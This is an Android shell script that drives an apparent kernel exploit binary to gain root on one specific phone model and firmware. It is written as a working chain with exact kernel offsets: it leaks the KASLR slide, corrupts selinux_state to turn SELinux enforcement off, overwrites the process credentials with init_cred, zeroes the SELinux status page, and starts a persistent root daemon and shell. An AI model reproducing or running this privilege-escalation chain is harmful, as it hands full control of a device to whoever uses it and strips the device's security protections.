#!/system/bin/sh
# root.sh - run a command as uid 0 on SH-51A (S3290 / 03.00.06 / 4.19.125-perf)
#
# Chain, in this order:
#   1. --fit            read the KASLR slide from the running image
#   2. --stack-probe    selinux_state <- a value with enforcing=0 but
#                       initialized!=0, i.e. a 64K-aligned image offset
#   3. --root-write     task->cred <- init_cred
#   4. --status-page    status_page->enforcing <- 0
#
# Step 2 is not optional. Without it the cred write still lands uid 0, but the
# process sits in the kernel domain and is denied capability{setuid,setgid} and
# fd{use}, so it can neither drop to a usable uid nor print anything.
#
# Step 2 must NOT zero the word. A zero also clears initialized, and then
# security_secid_to_secctx returns -EINVAL for every binder transaction that
# crosses a domain: system_server dies ~10 min later and the panel goes black.
# See the "Side effect" section of ../README_S3290.md.
#
# Step 4 is not optional either.  libselinux answers selinux_status_getenforce()
# from the page that /sys/fs/selinux/status mmaps, and the only writer of that
# page is sel_write_enforce(), which never runs while state->enforcing is
# already 0.  Without step 4 /sys/fs/selinux/enforce reads 0 while every process
# on the fast path still believes the kernel is enforcing.  It has to run as
# root: the perf breakpoints it uses sit in kernel space, and
# kernel/events/hw_breakpoint.c refuses those without CAP_SYS_ADMIN.
#
# Usage, on the device:
#   ./root.sh                 # id
#   ./root.sh 'ls -l /data'
#   ./root.sh -i              # interactive root shell
#   ./root.sh -d              # just start the root daemon for ./su
#
# Also starts ./sud (the root command daemon) so ./su -c '...' works from any
# process without paying for the chain again.  See sud.c for why a setuid
# binary cannot do this job on Android.
#
# Environment:
#   GHOSTLOCK   path to the built binary (default: next to this script)
set -u

DIR=$(cd "$(dirname "$0")" && pwd)
G=${GHOSTLOCK:-$DIR/ghostlock}
OUT=$DIR/.rootout

# Value written to selinux_state, as an offset from the (slid) image base.
# 64K-aligned so bytes 0 and 1 of the resulting address are zero (disabled=0,
# enforcing=0) while byte 3 stays non-zero (initialized). Must also be
# writable, because the parent-write shape stores into it as collateral;
# 0x2a20000 sits inside __log_buf, so that store only dirties dmesg.
VALOFF=0x2a20000
SELINUX_OFF=0x31b6000

[ -x "$G" ] || { echo "root.sh: no binary at $G (build it, or set GHOSTLOCK)" >&2; exit 1; }

S=$("$G" --fit 2>/dev/null | tr -d ' \r\n')
case "$S" in
  0x*) ;;
  *) echo "root.sh: KASLR fit failed (got '$S')" >&2; exit 1 ;;
esac

KASLR_SLIDE=$S STACK_PARENT_WRITE=1 STACK_VALUE_OFF=$VALOFF \
  STACK_TARGET_OFF=$SELINUX_OFF "$G" --stack-probe >/dev/null 2>&1

if [ "$(cat /sys/fs/selinux/enforce 2>/dev/null)" != "0" ]; then
  echo "root.sh: SELinux still enforcing, aborting before the cred write" >&2
  exit 1
fi

# Step 4, as root: zero the SELinux status page so the libselinux fast path
# agrees with /sys/fs/selinux/enforce.  Non-fatal: root still works without it,
# the fast path just keeps reporting 1.  Prefer the daemon (no second chain);
# fall back to another --root-write when it is not up yet.
zero_status_page() {
  if [ -x "$DIR/su" ] && "$DIR/su" -c true >/dev/null 2>&1; then
    "$DIR/su" -c "'$G' --status-page" 2>/dev/null | grep -q "agree: permissive"
  else
    "$G" --root-write "'$G' --status-page" 2>/dev/null | grep -q "agree: permissive"
  fi
}

if [ "${1:-}" = "-i" ]; then
  exec env KASLR_SLIDE=$S "$G" --root-write \
    "'$G' --status-page >/dev/null 2>&1; exec /system/bin/sh -i"
fi

# Bring the root daemon up (idempotent: a second bind fails quietly), so that
# ./su -c '...' works from any process without re-running the chain.
DAEMON=
if [ -x "$DIR/sud" ]; then
  DAEMON="'$DIR/sud' >/dev/null 2>&1;"
fi

# -d only starts the daemon and stops there.
if [ "${1:-}" = "-d" ]; then
  [ -n "$DAEMON" ] || { echo "root.sh: no sud next to the script" >&2; exit 1; }
  KASLR_SLIDE=$S "$G" --root-write "mkdir -p /data/adb/su; $DAEMON true" >/dev/null 2>&1
  sleep 1
  pidof sud >/dev/null 2>&1 && echo "root daemon running" || echo "root daemon failed to start"
  zero_status_page || echo "root.sh: warning: status page not zeroed" >&2
  exit 0
fi

rm -f "$OUT"
KASLR_SLIDE=$S "$G" --root-write "mkdir -p /data/adb/su; $DAEMON ( ${1:-id} ) > $OUT 2>&1" >/dev/null 2>&1
sleep 1
cat "$OUT" 2>/dev/null
rm -f "$OUT"

zero_status_page || echo "root.sh: warning: status page not zeroed" >&2
